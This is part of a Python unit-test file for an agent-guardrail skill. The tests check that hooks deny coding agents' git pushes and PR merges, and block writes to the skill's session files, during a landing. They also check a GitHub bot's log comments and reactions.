        self.assertEqual(self.bash("echo '{}' > sessions/claude-s1.json", cwd=self.land_home)[0], "deny")
        self.assertEqual(self.bash("mv land/sessions/claude-s1.json /tmp/x.json", cwd=parent)[0], "deny")
        for read in (f"sed -n 1,5p {self.land_home}/sessions/claude-s1.json", f"cp {self.land_home}/sessions/claude-s1.json /tmp/m.json",
                     "grep -r entry land/sessions"):
            self.assertEqual(self.bash(read, cwd=parent), ("pass", ""), read)

    def test_a_write_into_lands_folder_is_resolved_like_the_shell_would(self):
        """Fix review: `..` from a sibling folder, `$VAR` targets, and an unquoted redirect are writes; quoted text is not."""
        (self.land_home / "sessions").mkdir(parents=True)
        sibling = self.base / "elsewhere"
        sibling.mkdir()
        out = self.hook("PreToolUse", {"tool_name": "Edit", "tool_input": {"file_path": "../land/sessions/claude-s1.json", "old_string": "a",
                                                                          "new_string": "b"}}, cwd=sibling)
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")
        self.assertEqual(self.bash("echo x > $LAND_HOME/sessions/claude-s1.json")[0], "deny")
        self.assertEqual(self.bash("echo x>sessions/claude-s1.json", cwd=self.land_home)[0], "deny")
        self.assertEqual(self.bash("echo '>sessions/claude-s1.json'", cwd=self.land_home), ("pass", ""))
        self.assertEqual(self.bash("ls -la 2>&1 >/dev/null", cwd=self.land_home), ("pass", ""))

    def test_an_agent_without_a_session_variable_names_its_session_to_next(self):
        """Fix review: a bare `next` from Cursor would run with no caller, so it is denied with the exact command."""
        cursor = {"session_id": None, "conversation_id": "c1"}
        self.hook("beforeSubmitPrompt", {**cursor, "prompt": "ship it"}, agent="cursor")
        def decide(command):
            out = self.hook("preToolUse", {**cursor, "tool_name": "Shell", "tool_input": {"command": command}}, agent="cursor")
            return (out["permission"], out["agent_message"]) if out else ("pass", "")
        self.assertEqual(decide(f"{CLI} next --title 'feat: x' --body-file pr.md"),
                         ("deny", f"This agent's commands carry no session the CLI can read, so `next` would not find this landing: run it "
                                  f"as `{CLI} --session cursor:c1 next` with the same arguments."))
        self.assertEqual(decide(f"{CLI} --session cursor:c1 next --title 'feat: x' --body-file pr.md"), ("pass", ""))
        line = steward.sentinel_line(REF, False, "ab12")
        self.assertEqual(steward.for_caller(line, ("cursor", "c1")), line.replace(" until ", " until --session cursor:c1 ", 1))
        with unittest.mock.patch.dict(os.environ, {"CLAUDE_CODE_SESSION_ID": "s1"}):
            self.assertEqual(steward.for_caller(line, ("claude", "s1")), line)

    def test_slash_land_asks_for_no_run_mode_decision(self):
        """autorun's mode gate stays open after `/land`, and closed after `/demo`."""
        for name in ("land", "demo"):
            (self.skills / name).mkdir(parents=True)
            (self.skills / name / "SKILL.md").write_text(f"---\nname: {name}\ndescription: x\n---\n\n# {name}\n")
        self.say("/land")
        self.assertEqual(self.bash("ls"), ("pass", ""))
        self.hook("UserPromptSubmit", {"prompt": "/demo build it"}, session="s2")
        out = self.hook("PreToolUse", {"tool_name": "Bash", "tool_input": {"command": "ls"}}, session="s2")
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")

    def test_every_agent_gets_the_rule_in_its_own_format(self):
        gemini = self.hook("BeforeTool", {"tool_name": "run_shell_command", "tool_input": {"command": "git push"}}, agent="gemini")
        self.assertEqual(gemini["decision"], "deny")
        self.assertIn(OUTSIDE, gemini["reason"])
        cursor = {"session_id": None, "conversation_id": "c1"}
        out = self.hook("preToolUse", {**cursor, "tool_name": "Shell", "tool_input": {"command": "gh pr merge 3"}}, agent="cursor")
        self.assertEqual((out["permission"], out["user_message"]), ("deny", "A skill's hook rule held this call; the agent was told why."))
        self.assertIsNone(self.hook("beforeSubmitPrompt", {**cursor, "prompt": "ship it"}, agent="cursor"))
        briefed = self.hook("postToolUse", {**cursor, "tool_name": "Read", "tool_input": {}}, agent="cursor")
        self.assertIn("Land mode is on", briefed["additional_context"])
        self.assertIn(f"`{CLI} --session cursor:c1 next --title", briefed["additional_context"])
        self.assertIsNone(self.hook("postToolUse", {**cursor, "tool_name": "Read", "tool_input": {}}, agent="cursor"))
        copilot = self.hook("preToolUse", {"sessionId": "p1", "cwd": str(self.repo), "toolName": "bash", "toolArgs": json.dumps({"command": "git push"})},
                            agent="copilot")
        self.assertEqual(copilot["permissionDecision"], "deny")

    def test_a_delegate_is_not_entered_by_the_words_its_lead_wrote(self):
        self.env["AUTORUN_DELEGATE"] = "1"
        self.assertEqual(self.say("fix the test and commit"), "")
        self.assertIsNone(self.marker())


class Cheap(unittest.TestCase):
    def test_a_tool_call_with_no_git_or_gh_costs_no_parse_and_no_subprocess(self):
        """`ls`, a Read, an Edit of a project file, a prompt with no landing word, and a stop of a session with no marker
        pass in the shim: hooks.py, the model, and guard's parser are never imported, and no process starts. A prompt
        reads only the trigger words, with autorun's filter that its own rule set already loaded; a file tool's path is
        resolved by the command reader, which loads nothing heavier."""
        script = textwrap.dedent(f"""\
            import importlib.util, json, subprocess, sys
            sys.path.insert(0, {str(RUNTIME.parent)!r})
            from hook_runtime_lib.event import Event
            spec = importlib.util.spec_from_file_location("land_rules", {str(HOOK_RULES)!r})
            rules = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(rules)
            started = []
            subprocess.Popen.__init__ = lambda *a, **k: started.append(a)
            events = [Event("claude", "pre_tool", session="s", cwd="/w", tool="Bash", tool_input={{"command": "ls -la"}}),
                      Event("claude", "pre_tool", session="s", cwd="/w", tool="Read", tool_input={{"file_path": "/w/app.py"}}),
                      Event("claude", "pre_tool", session="s", cwd="/w", tool="Edit", tool_input={{"file_path": "/w/app.py", "old_string": "a", "new_string": "b"}}),
                      Event("claude", "prompt", session="s", cwd="/w", prompt="add a dark mode toggle"),
                      Event("claude", "post_tool", session="s", cwd="/w", tool="Read", tool_input={{}}),
                      Event("claude", "stop", session="s", cwd="/w")]
            print(json.dumps({{"decisions": [rules.handle(e) for e in events], "started": len(started),
                              "loaded": sorted(m for m in sys.modules if m.startswith(("land_lib", "guard_lib", "autorun_lib")))}}))
            """)
        with tempfile.TemporaryDirectory() as tmp:
            done = subprocess.run([sys.executable, "-c", script], capture_output=True, text=True, env={**os.environ, "LAND_HOME": tmp}, check=True)
        seen = json.loads(done.stdout)
        self.assertEqual((seen["decisions"], seen["started"]), ([["pass", None]] * 6, 0))
        heavy = {"land_lib.hooks", "land_lib.model", "land_lib.mode", "guard_lib.shell"}
        self.assertEqual(heavy & set(seen["loaded"]), set())

    def test_built_false_turns_every_land_rule_off(self):
        """With BUILT = False every event passes, and the user's `/land off` still ends the landing, silently, so turning
        the rules back on never revives a landing or waiver the user cancelled."""
        script = textwrap.dedent(f"""\
            import importlib.util, json, sys
            sys.path.insert(0, {str(RUNTIME.parent)!r})
            from hook_runtime_lib.event import Event
            spec = importlib.util.spec_from_file_location("land_rules", {str(HOOK_RULES)!r})
            rules = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(rules)
            from land_lib import mode
            events = [Event("claude", "pre_tool", session="s", cwd="/w", tool="Bash", tool_input={{"command": "git push"}}),
                      Event("claude", "prompt", session="s", cwd="/w", prompt="ship it, 這次不用給我 review")]
            on = [rules.handle(e)[0] for e in events]
            rules.BUILT = False
            off = [rules.handle(e) for e in events]
            left = rules.handle(Event("claude", "prompt", session="s", cwd="/w", prompt="/land off"))[0]
            m = mode.load("claude", "s")
            from land_lib import paths
            paths.config().write_text(json.dumps({{"exit": ["cancel ship"]}}))
            rules.BUILT = True
            rules.handle(Event("claude", "prompt", session="t", cwd="/w", prompt="ship it"))
            rules.BUILT = False
            rules.handle(Event("claude", "prompt", session="t", cwd="/w", prompt="please cancel ship"))
            custom = mode.active(mode.load("claude", "t"), False)
            print(json.dumps({{"on": on, "off": off, "left": left, "active": mode.active(m, False), "bypass": m.bypass is not None, "custom": custom}}))
            """)
        env = {k: v for k, v in os.environ.items() if not k.startswith("AUTORUN_")}
        with tempfile.TemporaryDirectory() as tmp:
            done = subprocess.run([sys.executable, "-c", script], capture_output=True, text=True, env={**env, "LAND_HOME": tmp}, check=True)
        self.assertEqual(json.loads(done.stdout),
                         {"on": ["deny", "context"], "off": [["pass", None]] * 2, "left": "pass", "active": False, "bypass": False, "custom": False})

    def test_no_rule_reaches_the_network(self):
        """Prompt, pre-tool, and stop decisions, in and outside land mode, with every socket refused in-process."""
        with tempfile.TemporaryDirectory() as tmp, unittest.mock.patch.dict(os.environ, {"LAND_HOME": tmp}), \
                unittest.mock.patch("socket.socket", side_effect=AssertionError("a hook reached the network")):
            sys.path.insert(0, str(RUNTIME.parent))
            self.addCleanup(sys.path.remove, str(RUNTIME.parent))
            from hook_runtime_lib.event import Event
            session = dict(agent="claude", session="s", cwd=tmp)
            self.assertEqual(hooks.handle(Event(kind="pre_tool", tool="Bash", tool_input={"command": "git commit -m x && git push"}, **session))[0], "deny")
            self.assertEqual(hooks.handle(Event(kind="prompt", prompt="ship it", **session))[0], "context")
            self.assertEqual(hooks.handle(Event(kind="pre_tool", tool="Bash", tool_input={"command": "gh pr create --fill"}, **session))[0], "deny")
            mode.bind("claude", "s", REF, model.PRClass.PENDING)
            self.assertEqual(hooks.handle(Event(kind="stop", **session))[0], "block")



class GateVersion(unittest.TestCase):
    LAND = ROOT / "skills" / "shared" / "land"

    def test_the_gate_version_moves_with_every_change_to_the_gate(self):
        parts = [(self.LAND / p).read_bytes() for p in ("scripts/land_lib/policy.py", "assets/land-policy.yml", "assets/land-refresh.yml")]
        lock = json.loads((self.LAND / "assets" / "gate.lock").read_text())
        self.assertEqual(lock["version"], policy.GATE_VERSION)
        self.assertEqual(hashlib.sha256(b"\0".join(parts)).hexdigest(), lock["sha256"],
                         "the gate changed: raise policy.GATE_VERSION, then write its new version and sha256 to assets/gate.lock")

    def test_setup_refuses_to_replace_a_newer_gate_and_reads_an_unversioned_one_as_v0(self):
        rendered = setup.render_workflow(model.WORKFLOW_PATH, 424242)
        self.assertEqual(setup.gate_version(rendered), policy.GATE_VERSION)
        self.assertEqual(setup.gate_version("name: land-policy\n"), 0)
        newer = rendered.replace(f"GATE_VERSION = {policy.GATE_VERSION}\n", f"GATE_VERSION = {policy.GATE_VERSION + 1}\n")
        refusals = setup.audit(found(workflows=((model.WORKFLOW_PATH, newer),)), setup.desired(CONFIGURED, 424242)).refusals
        self.assertIn(f"{model.WORKFLOW_PATH} on main is land gate v{policy.GATE_VERSION + 1}, newer than this land's "
                      f"v{policy.GATE_VERSION}; update the skills (`skit update`) and run setup again", refusals)
        self.assertNotIn("newer than this land", " ".join(setup.audit(found(workflows=((model.WORKFLOW_PATH, rendered),)),
                                                                        setup.desired(CONFIGURED, 424242)).refusals))


class AppId(unittest.TestCase):
    def test_the_bot_reads_its_apps_id_with_its_own_token_and_setup_refuses_without_it(self):
        send, calls = fake_send([(200, {"id": 6004520, "slug": "cychien-land"})])
        bot = github.Bot(SITE, gateway=minted("ghs_r"), send=send)
        bot._login = "cychien-land[bot]"
        self.assertEqual(bot.app_id(), 6004520)
        self.assertEqual(calls[0][:2], ("GET", "https://api.github.com/apps/cychien-land"))
        unknown = found(app=setup.AppStatus(True, "cychien-land[bot]"))
        self.assertIn("could not learn the id of the App cychien-land[bot] pushes as, which land/policy needs to trust its "
                      "preview/boot; run setup again", setup.audit(unknown, setup.desired(CONFIGURED)).refusals)
        self.assertNotIn("could not learn", " ".join(setup.audit(found(), setup.desired(CONFIGURED, 424242)).refusals))


class LogAndReactions(unittest.TestCase):
    """Rounds and waivers share one log comment edited in place; people's PR comments get the bot's reactions."""

    ROUND_1 = model.Round(dataclasses.replace(RECEIPT, cause="review", failed=("[IC_1] cychien: rename it",)), R1)
    ROUND_2 = model.Round(dataclasses.replace(RECEIPT, round=2, prior=R1), R2)

    def bot(self, answers):
        send, calls = fake_send(answers)
        return github.Bot(SITE, gateway=minted(*(f"ghs_{i}" for i in range(8))), send=send), calls

    def test_the_first_record_opens_the_log_and_the_next_edits_it_keeping_both(self):
        bot, calls = self.bot([(201, {})])
        self.assertTrue(bot.journal(snap(), self.ROUND_1, "Fix round 1 of 2 (review: rename it), pushed as 333333333333."))
        posted = calls[0][2]["body"]
        self.assertEqual((calls[0][0], calls[0][1]), ("POST", "https://api.github.com/repos/cychien/site/issues/12/comments"))
        self.assertEqual(posted.split("\n")[1:], [github.LOG_TITLE, "", "- Fix round 1 of 2 (review: rename it), pushed as 333333333333."])
        self.assertEqual(github.journal_entries(posted), (self.ROUND_1,))

        bot, calls = self.bot([(200, {"body": posted}), (200, {})])
        logged = snap(journal=(self.ROUND_1,), journal_log=901)
        self.assertTrue(bot.journal(logged, self.ROUND_2, "Fix round 2 of 2 (ci: test),\npushed as 444444444444."))
        self.assertEqual([(m, u) for m, u, _, _ in calls], [("GET", "https://api.github.com/repos/cychien/site/issues/comments/901"),
                                                           ("PATCH", "https://api.github.com/repos/cychien/site/issues/comments/901")])
        edited = calls[1][2]["body"]
        self.assertEqual(edited.split("\n")[1:], [github.LOG_TITLE, "", "- Fix round 1 of 2 (review: rename it), pushed as 333333333333.",
                                                  "- Fix round 2 of 2 (ci: test), pushed as 444444444444."])
        self.assertEqual(github.journal_entries(edited), (self.ROUND_1, self.ROUND_2))

    def test_an_entry_the_log_already_holds_is_not_written_again(self):
        bot, calls = self.bot([(200, {"body": github.log_text((self.ROUND_1,), ("one",))})])
        self.assertFalse(bot.journal(snap(journal_log=901), self.ROUND_1, "one"))
        self.assertEqual([m for m, _, _, _ in calls], ["GET"])

    def test_a_reply_in_words_and_a_parking_stay_comments_of_their_own(self):
        bot, calls = self.bot([(201, {}), (201, {})])
        bot.journal(snap(journal_log=901), model.Replied(("IC_1",)), "> why?\n\nbecause")
        bot.journal(snap(journal_log=901), model.Parked(H), "Parked: ...")
        self.assertEqual([(m, u.rsplit("/", 2)[-2:]) for m, u, _, _ in calls], [("POST", ["12", "comments"])] * 2)
        self.assertEqual(calls[0][2]["body"], github.journal_text(model.Replied(("IC_1",))) + "\n> why?\n\nbecause")

    def test_the_snapshot_reads_the_log_and_older_single_entry_comments_and_knows_the_logs_id(self):
        def comment(body, author="cychien-land[bot]", kind="Bot", db=None):
            return {"id": "IC_x", "databaseId": db, "author": {"login": author, "__typename": kind}, "body": body, "createdAt": "2026-12-01T09:00:00Z"}
        bypass = model.BypassRecorded("這次不用給我 review")
        comments = [comment(github.journal_text(bypass) + "\nwaived"), comment(github.log_text((self.ROUND_1,), ("one",)), db=901),
                    comment(github.log_text((self.ROUND_2,), ("two",)), author="mallory", kind="User", db=902)]
        s = github.parse_snapshot(SITE, pr_node(), ("test",), "cychien-land[bot]", issue_comments=comments)
        self.assertEqual((s.journal, s.journal_log), ((bypass, self.ROUND_1), 901))

    def test_a_review_round_marks_the_peoples_comments_it_takes_up_then_thumbs_them_up_once_the_fix_is_pushed(self):
        fb = model.Feedback("IC_1", "cychien", "2026-12-01T10:00:00Z", "rename the file")
        thread = model.Thread("PRRT_1", "src/app.py", 4, False, "PRRC_2", "agent", "cychien", "use a set here")
        s = snap(feedback=(fb,), threads=(thread,))
        self.assertEqual(planned(s).actions, (model.React(("IC_1",), "EYES"),))
        pushed = planned(s, t=dataclasses.replace(ON_BRANCH, unpushed=(FIX,)))
        self.assertEqual(pushed.actions[1:], (model.React(("IC_1",), "THUMBS_UP", "EYES"),))
        self.assertEqual(planned(snap(threads=(thread,))).actions, ())

    def test_reactions_are_added_then_the_old_one_taken_off(self):
        bot, calls = self.bot([(200, {"data": {}})] * 2)
        bot.react(("IC_1",), "THUMBS_UP", "EYES")
        self.assertEqual([(c[2]["variables"], "removeReaction" in c[2]["query"]) for c in calls],
                         [({"id": "IC_1", "content": "THUMBS_UP"}, False), ({"id": "IC_1", "content": "EYES"}, True)])
        github.UserHands.react(bot, ("IC_1",), "EYES")


if __name__ == "__main__":
    unittest.main()
